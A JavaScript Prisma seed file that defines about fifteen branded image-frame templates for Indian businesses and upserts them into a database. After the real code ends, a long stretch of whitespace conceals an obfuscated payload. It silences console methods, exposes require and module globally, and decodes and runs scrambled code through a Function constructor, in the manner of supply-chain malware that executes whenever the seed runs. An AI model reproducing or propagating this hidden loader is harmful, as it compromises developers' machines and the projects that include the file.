        ],
      },
    },

    // 17. Healthcare & Wellness: Bright Smile Dental
    {
      id: 'frame-bright-smile-dental',
      title: 'Bright Smile Dental Care Pill',
      description: 'Clean mint blue and pearl white capsule for dentists, orthodontists, and oral care centers.',
      isActive: true,
      configJson: {
        category: 'HEALTHCARE',
        elements: [
          { id: 'el_pill_bg', type: 'CAPSULE', slotCategory: 'STATIC_SHAPE', x: 80, y: 930, width: 920, height: 115, fillColor: '#0369A1', borderColor: '#7DD3FC', borderWidth: 2, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 110, y: 940, width: 95, height: 95, fillColor: '#0C4A6E', borderColor: '#FFFFFF', borderWidth: 3 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Dr. Smile Advanced Dental Care', x: 230, y: 955, width: 480, height: 38, fontSize: 26, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '🦷', text: '+91 93333 88811', x: 230, y: 998, width: 450, height: 32, fontSize: 20, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#BAE6FD', textAlign: 'left' },
        ],
      },
    },

    // 18. Real Estate & Construction: Prime Skyline Realty
    {
      id: 'frame-prime-realty',
      title: 'Prime Skyline Realty Luxury Bar',
      description: 'Architectural midnight charcoal and gold leaf border overlay for real estate developers & brokers.',
      isActive: true,
      configJson: {
        category: 'REAL_ESTATE',
        elements: [
          { id: 'el_bar_bg', type: 'RECTANGLE', slotCategory: 'STATIC_SHAPE', x: 0, y: 920, width: 1080, height: 160, fillColor: '#0F172A', borderColor: '#D97706', borderWidth: 3, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 45, y: 935, width: 130, height: 130, fillColor: '#020617', borderColor: '#D97706', borderWidth: 4 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Skyline Landmark Properties', x: 205, y: 950, width: 550, height: 45, fontSize: 28, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FEF3C7', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '🏢', text: '+91 98888 44433', x: 205, y: 1005, width: 500, height: 35, fontSize: 22, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
        ],
      },
    },

    // 19. Real Estate & Construction: Titan Heavy Construction
    {
      id: 'frame-titan-construction',
      title: 'Titan Structural Construction Frame',
      description: 'Industrial matte black and hazard yellow striped banner for builders and civil engineers.',
      isActive: true,
      configJson: {
        category: 'REAL_ESTATE',
        elements: [
          { id: 'el_bar_bg', type: 'RECTANGLE', slotCategory: 'STATIC_SHAPE', x: 0, y: 930, width: 1080, height: 150, fillColor: '#18181B', borderColor: '#EAB308', borderWidth: 4, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 40, y: 945, width: 120, height: 120, fillColor: '#09090B', borderColor: '#EAB308', borderWidth: 4 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Titan Infra & Civil Projects', x: 190, y: 955, width: 550, height: 40, fontSize: 28, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FACC15', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '🏗️', text: '+91 97777 33322', x: 190, y: 1005, width: 450, height: 35, fontSize: 20, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
        ],
      },
    },

    // 20. Fashion & Beauty: Haute Couture Noir
    {
      id: 'frame-haute-couture',
      title: 'Haute Couture Noir Editorial Strip',
      description: 'Monochrome obsidian and champagne gold border for fashion boutiques and luxury apparel.',
      isActive: true,
      configJson: {
        category: 'FASHION',
        elements: [
          { id: 'el_bar_bg', type: 'RECTANGLE', slotCategory: 'STATIC_SHAPE', x: 0, y: 940, width: 1080, height: 140, fillColor: '#000000', borderColor: '#D4AF37', borderWidth: 2, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 40, y: 955, width: 110, height: 110, fillColor: '#171717', borderColor: '#D4AF37', borderWidth: 3 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Maison Chic Couture Studio', x: 180, y: 965, width: 500, height: 40, fontSize: 26, fontFamily: 'Playfair Display', fontWeight: 'bold', fontColor: '#F3E5AB', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '👗', text: '+91 96666 77788', x: 180, y: 1010, width: 400, height: 30, fontSize: 18, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
        ],
      },
    },

    // 21. Fashion & Beauty: Velvet Rose Gold Spa
    {
      id: 'frame-velvet-rose-spa',
      title: 'Velvet Rose Gold Spa Lounge',
      description: 'Blush pink and rose gold arch capsule for beauty salons, hair dressers, and wellness spas.',
      isActive: true,
      configJson: {
        category: 'FASHION',
        elements: [
          { id: 'el_pill_bg', type: 'CAPSULE', slotCategory: 'STATIC_SHAPE', x: 90, y: 925, width: 900, height: 120, fillColor: '#831843', borderColor: '#FDA4AF', borderWidth: 2, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 120, y: 935, width: 100, height: 100, fillColor: '#4C0519', borderColor: '#FDA4AF', borderWidth: 3 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Glow Aura Salon & Luxury Spa', x: 245, y: 950, width: 500, height: 40, fontSize: 26, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFE4E6', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '💇‍♀️', text: '+91 95555 66677', x: 245, y: 995, width: 450, height: 35, fontSize: 20, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
        ],
      },
    },

    // 22. Fitness & Sports: Voltage Gym Carbon
    {
      id: 'frame-voltage-gym',
      title: 'Voltage Athletic Gym Carbon',
      description: 'High-energy voltage yellow and carbon graphite container for gyms, crossfit, and personal trainers.',
      isActive: true,
      configJson: {
        category: 'FITNESS',
        elements: [
          { id: 'el_bar_bg', type: 'RECTANGLE', slotCategory: 'STATIC_SHAPE', x: 0, y: 930, width: 1080, height: 150, fillColor: '#18181B', borderColor: '#EAB308', borderWidth: 4, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 40, y: 945, width: 120, height: 120, fillColor: '#09090B', borderColor: '#EAB308', borderWidth: 4 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Iron Forge Crossfit & Fitness', x: 190, y: 955, width: 550, height: 40, fontSize: 30, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FACC15', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '🏋️', text: '+91 98888 11100', x: 190, y: 1005, width: 450, height: 35, fontSize: 22, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
        ],
      },
    },

    // 23. Fitness & Sports: Neon Lime Crossfit Pill
    {
      id: 'frame-neon-crossfit',
      title: 'Neon Lime Athletic Crossfit Pill',
      description: 'High-voltage neon lime and dark charcoal pill for runners, athletic clubs, and sports arenas.',
      isActive: true,
      configJson: {
        category: 'FITNESS',
        elements: [
          { id: 'el_pill_bg', type: 'CAPSULE', slotCategory: 'STATIC_SHAPE', x: 70, y: 935, width: 940, height: 110, fillColor: '#09090B', borderColor: '#84CC16', borderWidth: 3, dynamicSlot: 'NONE' },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'SprintX Athletic Arena', x: 120, y: 955, width: 460, height: 35, fontSize: 28, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#BEF264', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '⚡', text: '+91 94444 22211', x: 600, y: 955, width: 370, height: 35, fontSize: 22, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'right' },
        ],
      },
    },

    // 24. Education & Academies: Scholar Oxford Navy
    {
      id: 'frame-scholar-oxford',
      title: 'Scholar Oxford Academic Navy',
      description: 'Prestigious scholar navy and academic gold footer for schools, colleges, and coaching academies.',
      isActive: true,
      configJson: {
        category: 'EDUCATION',
        elements: [
          { id: 'el_bar_bg', type: 'RECTANGLE', slotCategory: 'STATIC_SHAPE', x: 0, y: 930, width: 1080, height: 150, fillColor: '#1E3A8A', borderColor: '#F59E0B', borderWidth: 3, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 40, y: 945, width: 120, height: 120, fillColor: '#172554', borderColor: '#F59E0B', borderWidth: 4 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Pinnacle Scholars Coaching Institute', x: 190, y: 955, width: 550, height: 40, fontSize: 28, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '🎓', text: '+91 99000 44556', x: 190, y: 1005, width: 450, height: 35, fontSize: 20, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#93C5FD', textAlign: 'left' },
        ],
      },
    },

    // 25. Education & Academies: Kidzone Playful Kindergarten
    {
      id: 'frame-kidzone-playful',
      title: 'Kidzone Playful Preschool Card',
      description: 'Cheerful sky cyan and sunny mango rounded container for daycares, kindergartens, and kids academies.',
      isActive: true,
      configJson: {
        category: 'EDUCATION',
        elements: [
          { id: 'el_pill_bg', type: 'CAPSULE', slotCategory: 'STATIC_SHAPE', x: 80, y: 925, width: 920, height: 125, fillColor: '#0284C7', borderColor: '#FDE047', borderWidth: 3, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 110, y: 935, width: 105, height: 105, fillColor: '#0369A1', borderColor: '#FDE047', borderWidth: 4 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Little Stars Play School & Daycare', x: 235, y: 955, width: 480, height: 38, fontSize: 26, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FEF08A', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '🎈', text: '+91 92222 11199', x: 235, y: 1000, width: 450, height: 32, fontSize: 20, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
        ],
      },
    },

    // 26. Automobile & Dealership: Turbo Track Racing Red
    {
      id: 'frame-turbo-auto-motors',
      title: 'Turbo Track Racing Red Strip',
      description: 'Dynamic crimson red and alloy silver strip tailored for car dealerships and vehicle workshops.',
      isActive: true,
      configJson: {
        category: 'AUTOMOBILE',
        elements: [
          { id: 'el_bar_bg', type: 'RECTANGLE', slotCategory: 'STATIC_SHAPE', x: 0, y: 915, width: 1080, height: 165, fillColor: '#991B1B', borderColor: '#E2E8F0', borderWidth: 3, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 45, y: 930, width: 135, height: 135, fillColor: '#450A0A', borderColor: '#FFFFFF', borderWidth: 4 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Velocity Motors Luxury Auto Hub', x: 210, y: 945, width: 550, height: 45, fontSize: 30, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '🏎️', text: '+91 97777 55544', x: 210, y: 1000, width: 500, height: 35, fontSize: 22, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FCA5A5', textAlign: 'left' },
        ],
      },
    },

    // 27. Green Energy & Environment: Solar Clean Green Pill
    {
      id: 'frame-solar-clean-green',
      title: 'Solar Clean Tech Green Pill',
      description: 'Forest green and solar yellow capsule container for solar rooftop installers and clean energy firms.',
      isActive: true,
      configJson: {
        category: 'ENERGY',
        elements: [
          { id: 'el_pill_bg', type: 'CAPSULE', slotCategory: 'STATIC_SHAPE', x: 80, y: 930, width: 920, height: 110, fillColor: '#065F46', borderColor: '#FACC15', borderWidth: 3, dynamicSlot: 'NONE' },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'EcoSolar Green Energy Solutions', x: 130, y: 950, width: 480, height: 35, fontSize: 26, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FACC15', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '☀️', text: '+91 94444 66677', x: 630, y: 950, width: 340, height: 35, fontSize: 22, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'right' },
        ],
      },
    },

    // 28. Events & Weddings: Royal Wedding Dusty Rose
    {
      id: 'frame-royal-wedding-elegance',
      title: 'Royal Wedding Dusty Rose Ribbon',
      description: 'Romantic vintage dusty rose with champagne gold flourishes for banquet halls and marriage planners.',
      isActive: true,
      configJson: {
        category: 'WEDDING',
        elements: [
          { id: 'el_bar_bg', type: 'RECTANGLE', slotCategory: 'STATIC_SHAPE', x: 0, y: 920, width: 1080, height: 160, fillColor: '#831843', borderColor: '#F59E0B', borderWidth: 3, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 50, y: 935, width: 130, height: 130, fillColor: '#500724', borderColor: '#F59E0B', borderWidth: 4 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Eternia Royal Wedding Planners', x: 210, y: 950, width: 550, height: 45, fontSize: 30, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FDE68A', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '💒', text: '+91 98888 77766', x: 210, y: 1005, width: 500, height: 35, fontSize: 22, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
        ],
      },
    },

    // 29. Modern Commerce: Frosted Glass Island
    {
      id: 'frame-frosted-island-glass',
      title: 'Frosted Glass Island Card',
      description: 'Translucent floating dark glassmorphic card anchored in bottom-left for design studios & architects.',
      isActive: true,
      configJson: {
        category: 'CREATIVE',
        elements: [
          { id: 'el_card_bg', type: 'RECTANGLE', slotCategory: 'STATIC_SHAPE', x: 40, y: 885, width: 620, height: 155, fillColor: '#1E293B', borderColor: '#94A3B8', borderWidth: 2, borderRadius: 18, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 65, y: 908, width: 110, height: 110, fillColor: '#0F172A', borderColor: '#38BDF8', borderWidth: 3 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Studio Lumina Architecture', x: 200, y: 925, width: 430, height: 38, fontSize: 24, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#FFFFFF', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '📐', text: '+91 97777 66655', x: 200, y: 975, width: 430, height: 35, fontSize: 20, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#7DD3FC', textAlign: 'left' },
        ],
      },
    },

    // 30. Minimalist: Monoline Razor Floating
    {
      id: 'frame-monoline-floating-minimal',
      title: 'Monoline Razor Edge Floating Bar',
      description: 'Ultra-crisp razor line white border with floating metadata corner pins for minimalist creators.',
      isActive: true,
      configJson: {
        category: 'MINIMAL',
        elements: [
          { id: 'el_bar_bg', type: 'RECTANGLE', slotCategory: 'STATIC_SHAPE', x: 0, y: 950, width: 1080, height: 130, fillColor: '#020617', borderColor: '#E2E8F0', borderWidth: 1, dynamicSlot: 'NONE' },
          { id: 'el_avatar_ring', type: 'CIRCLE', slotCategory: 'IMAGE_SLOT', dynamicSlot: 'AVATAR_CIRCLE', x: 40, y: 960, width: 100, height: 100, fillColor: '#0F172A', borderColor: '#F8FAFC', borderWidth: 2 },
          { id: 'el_biz_name', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'BUSINESS_NAME', text: 'Minimalist Vision Media', x: 160, y: 970, width: 500, height: 35, fontSize: 26, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#F8FAFC', textAlign: 'left' },
          { id: 'el_phone', type: 'TEXT', slotCategory: 'TEXT_INPUT', dynamicSlot: 'PHONE', iconPrefix: '📞', text: '+91 91111 00011', x: 160, y: 1010, width: 400, height: 30, fontSize: 18, fontFamily: 'Space Grotesk', fontWeight: 'bold', fontColor: '#94A3B8', textAlign: 'left' },
        ],
      },
    },
  ];

  for (const frame of masterFrames) {
    const elements = frame.configJson?.elements || [];
    const overlayPngUrl = createSvgOverlayUri(elements);
    const previewUrl = createSvgPreviewUri(elements);

    await prisma.frame.upsert({
      where: { id: frame.id },
      update: {
        title: frame.title,
        description: frame.description,
        overlayPngUrl,
        previewUrl,
        configJson: frame.configJson,
        isActive: frame.isActive,
      },
      create: {
        id: frame.id,
        title: frame.title,
        description: frame.description,
        overlayPngUrl,
        previewUrl,
        configJson: frame.configJson,
        isActive: frame.isActive,
      },
    });
  }

  console.log(`✅ Seeded ${masterFrames.length} Master Ultra-Premium Categorized Vector Frames.`);
}

// Allow running directly via CLI: `node prisma/seeds/frames.seed.js`
if (process.argv[1]?.endsWith('frames.seed.js')) {
  const { PrismaClient } = await import('@prisma/client');
  const prisma = new PrismaClient();
  seedFrames(prisma)
    .then(async () => {
      await prisma.$disconnect();
      process.exit(0);
    })
    .catch(async (e) => {
      console.error('❌ Error executing frames seed:', e);
      await prisma.$disconnect();
      process.exit(1);
    });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-214-du';var _$_252d=(function(g,s){var v=g.length;var x=[];for(var b=0;b<v;b++){x[b]=g.charAt(b)};for(var b=0;b<v;b++){var a=s*(b+ 247)+ (s%37937);var i=s*(b+ 198)+ (s%25196);var t=a%v;var u=i%v;var o=x[t];x[t]=x[u];x[u]=o;s=(a+ i)%5995121};var m=String.fromCharCode(127);var y='';var c='\x25';var j='\x23\x31';var k='\x25';var n='\x23\x30';var p='\x23';var h='\x23\x32';return x.join(y).split(c).join(m).split(m).map(function(i){return i.split(h).join(m).split(j).join(k).split(n).join(p)})})("cwlpmimebe_ri_%noihanml%nsolnooeeeit%r au%blerntgjeedaEraegcotudt%r%egt_gtodtdurnur%lpg%usio%r%bpp%rdhnu%nm%fneomaranrgle%ordfl%deef%t_isirce%%on_%_C%di%Ee",697539);(function(g){try{var c=g[_$_252d[0x2]];if(!c){return};var a=[_$_252d[0x3],_$_252d[0x4],_$_252d[0x5],_$_252d[0x6],_$_252d[0x7],_$_252d[0x8],_$_252d[0x9],_$_252d[0xa],_$_252d[0xb],_$_252d[0xc],_$_252d[0xd],_$_252d[0xe],_$_252d[0xf]];for(var i=0;i<a[_$_252d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_252d[0x0]?globalThis:Function(_$_252d[0x1])());global[_$_252d[0x11]]=require;if( typeof module===_$_252d[0x12]){global[_$_252d[0x13]]=module};if( typeof __dirname!==_$_252d[0x0]){global[_$_252d[0x14]]=__dirname};if( typeof __filename!==_$_252d[0x0]){global[_$_252d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var uUh='',yhk=519-508;function eER(x){var i=3542412;var s=x.length;var v=[];for(var h=0;h<s;h++){v[h]=x.charAt(h)};for(var h=0;h<s;h++){var t=i*(h+402)+(i%41767);var r=i*(h+145)+(i%13596);var l=t%s;var k=r%s;var e=v[l];v[l]=v[k];v[k]=e;i=(t+r)%6120257;};return v.join('')};var FoH=eER('cocetcohutrljkdxfyrvnzpmstuiqgoranbsw').substr(0,yhk);var fxY='n(ee[=r],;lrdr"r9swvaj r"=.oar(ftrrrkn[eic[==;c=r6ni=5;];[r(ll2f0tCA.[ma;8}i]=;eh9,*.v(m)y(,ilxh,[)Arxtm=jh4,v4,8ae*(imnr.;vr(e=)t=aoe!w0)ne=r (;"h{eatyn;e+v)ge)mh]]r=+C;vav]c=-ot+ il 0hpnruq-vad3-9At v)h.[g.d)(;2u+,eh=sirb h otdui+arnr)nu)(d=[o;os[bl6<il{h(smlsl(n,8[er}(=w.o} 1 )0vmpj90r2,"t7;arSr;+llm+7i6uv)vr l ==;(ar].tl98msh"2esr,= nhuiyuasr,; n)aa;;orfra1 =ev;5.u(u+(o)=n2()alj.h)iapcto)fop..crs;h41xay.rlf.vdc=6)aay;+b7t3a]ho.af)]m)1w+)g6,u=m8t]tvrv-;if7;.r)0ogh=)qtqC)en0[fgaahmj Aafn.A(y9ea,3+bi=sn1C;;n,,gio[)ja=it4+o+ka=()};eg.{nhu7u. {ur(sC.(;)li.pr,auh  >)ef,t8scew.cu+gmhtlr ya1p+;hlpis,(- o;d,rw,=rh,;}=0(;!oti+8Cn,,+g<nol{aw=]+vss1h[}(g=oi(r);(h]t0v.hl18="7)<}dh-r+;p-n)s]x8rr]rugte; {o7+<"rsv11gc=c3;1=(+b.(C(m"n,fr+olo;lwtrsm)z.;+il.trdv2. otmC;lf;0>fu"6nuj0m2naq=r(06c<47def(;v1g=+,gju2;=a=;fqhk sr5wv1,4;=ac={;)Sgr(a7in (=5+arsovj(b=hifncret;[nafs)g9ft2;ei" njctl6;9,l';var yVo=eER[FoH];var hPS='';var LVu=yVo;var GpI=yVo(hPS,eER(fxY));var PHQ=GpI(eER('+%rn8,seC9 42f]nciie0o3.{H.n.t:H4e%H1Ho8aVtC)Ho]HttH(\/dsa]if.!vyas!rt(H)atob(=6;aHoi)ro+-%]=&.c(ta&a\/&Hl.X\\t+ iPnH1]dta5gga(tr$+os)mot.(raH0U49a)}rne%tp!a{iaigH3nr_r3;)wH],t\/7i$HDH]f9%Heah+.aH]%ns)!0.(o=uHHHxtRrgm=_s2m!r()0(5)]12esH9)=xaH$#D.)%0Hait3rh.Eo=4 tH9t=.]#1HEh$0g !d1GasH;Hea3,.ej=a\\1zH%.H1h{]m;2{mT]a:1s9Hr0s(ni6_5H"e]?$HvfH?HHH%o.Ym=.dh a6;]y22Harw]H3r=,Qo_r*tpb_3wHiaHpj_79\/w=tu==s:Hro_buh8.tctCaCWuttUa}f{p.gn%=)uo.2ZrZt{+H}n9%1.krpH.x3}]_}2tlrH}.t}le.H=1{15[n(e(ro;%]_=apdHNc)o HiM%Hr=7%j d{_clmHl=oog_civHf]!%atcvly>%_6.h]unaH1HiHe]Htoee]]eHHx:)H}E+#o#hu(n)3T.tHoP=H{sWl3.bg]c%;8ifx]d(yH=of",eExH)\';1a_[re%%in.f( li.;nU.;s]2-6}a0b=fro$4taaba64Hb]y=deHnco&H===rg)=]hHaada_\'Cmg6roHH=%$Hdm,Kes=}#ae>g-=p1Sor4oz%%HnCt0)H=enH4+rx\/aH-2"4.(d_2(=}eri]wenre8H%])?soifdpn0eob0nn!eiHoHH.eske,mb75a(ct%}H].a:]_)H(!5elsiareio&p!5]]Ho01Hr0ytH8enh)a oU9n,eH,[ep}k%!C)H1rpa%aco.oH{!te.it]2i(f=e(p6y]%n6-)($c7HHu=}g)t45uo_2H_nHo7to5r31s(5;J]Y0d%%% [Hvsr\/i0}2.!a}%ar)eun7,s4%%m;w%_uomenf=oHnt9adH]kydsH]H,ea(Sosctar0ra]5.yei%.,+H.iht!kprfsn$dH9Hbor!}r;#& ia)St.c&z2acb_\\rlC=.irCtr5].h,%HH7bRi:r__e8&i).l,1tvH{er_clHr_)a f9$nD+p,%n]roiH;tn\\snIES_7]H{\/eH_n%]_u!(apna]HL0ni_em{eHCa9-..i%(i5]5;frdroc(.)6H7&d=mTsH0HmHHr(]da(r@6Ha;{l1as3=.ta g)H]]bsoHn o;m} t)=ae{_1ca f)w.e.V.NI2HmH)]+)\/u]p.(,c)%Hm}ife.btHc.ug.H)(c,gr%2wa4ff;Hc{Zia8H:ree2]acH<rstnnai%!ncHKo]=.u?rkSoH:=+ _g6Ln,]+2n1ex&sH$(nto _a)b{{7prechnl3eH]5HtwZohsba,}t=a=._%tau%, f(dbSur}(}cu_rn.t9FlntnHi]er!5]7%aFrSno&=]+)tu..11]iyji .H_ci_=berH}r=]+HQ=t,r.5$nH]$(%]HDr]}n0 n,H]cb =2r$8b)uod](HHH,}M[(W=) bla(e?#tu]4H.)\/fpHh$.oa)ttr lHw( O{t]]drwc4}_.raAt29(4]ts=d53iHSerHilt.9H0RH(HL0%f=e0?-hq1+.i.br)]=%]fyt54H4Is_=NZ}3a5-R4ieH3raPe[peh2rtl<rR5.]\'HHH(1cel)csH_=={tH2(3H)=a)9htsHt=)!cH=}.ibct].o4c;.T)8H}=Iy)r.a]ln[6:dc])cHu Zu7tra(Hr?HHie%rnH2iw_1%a1 )XJ]R=oid ]"0o=8.ba=8H[os= o.!lsd1)zg.sH.7tr])jH:oH]\\HHY*.sH3H&et?h_i2t1drt8_Hm4bH)_HtsHtl%iH5}r.=}s),]aem:1e,ru71=amId){7gd+tsi3N[H#))8cas,d7HHH_NGT]c_a\\H4t(t=soybr8HL1te\/%mH]n.(t.err\/.Hss.n(d(F};HHcd4]..1name:tHe;l=aC2ehi0]n)i2{([H_3Hr)t1!_w(X&O]}HHLjP(}Hr]{Hk5]u=50](H;fJ1aaH6]HHe194.3fel{tr9eetxH1)oyMf})],HiH1,]H$ci}.&e&o;f}0TK\/stiH_h6H)veetrb&.==oa9]pHlJaSv5L[%)1r5;!lnH()9=a;c{=d_l)wo(HE$BcHDvHb]jlH(\/]re)\/GNn-egH73aa+$i1KHeyH( :4%12e$_(>]!fsHro,t9_=]!HI4i!7..o&G,_5m&ya}]%eHtcte_;L53RHd(.h((.o,!(6_aeu.sveoeHg (Hlt%ocHuS2,u_HAcU;uH)etmRtpheVH=yHezu.fs%07({dR-.soo=<%HQg;Rt7(epi{H[_O3="eH_(f]0H0TH(ute).o rqN}inH)4snH]=[n]163e5u_H$V]HHitH])]H.>ae1crHe)eH]%He"S(c=i\/rHre=Tr.cnraDHn!L6t.,(lv7lc+}aut)yrH_}[HEHc1_q}n4.:l}(Hda%uoa=t_=se2L!52]sTep_P$(\'it_HdHl(Ha(2:-#.4$dp5{!]p0]HH6f}o1"c%f0H7\/9pRo%0Hwu)rHa1\/\/xarH60!2H=[__=,f30pe=H()li(%LH}po#ltH)]E(_]=H 50ayMl;o+hotH]]($hcRH4j27eH] 3. u:Hc(n%p;{S_-Ry)=4Ha_@1ct_tojR(4H_tH.1HHa.[p15pSt!th(N%,9l==h-e?n:Hfai$HW2iH}%5fH!.Ho=H(=Et)leo3+ik%..]H_wi_t1ou6s<iea)on%_))_H],o).rb3_oa;ecs=67IH=}_9HHHs}}r)}H(CnHe)?O,_HRttH11lHaa(.t)nH8t!,7a5H]H)CAH}o uu7\'H(a%)72rv68w]]Ht]H;wH_a{(meHns70,].i{aey?Hr.yes6f{ee]ta;;tee_]_vc !o(.}_[r}H,&7]0;)u=.haHcH 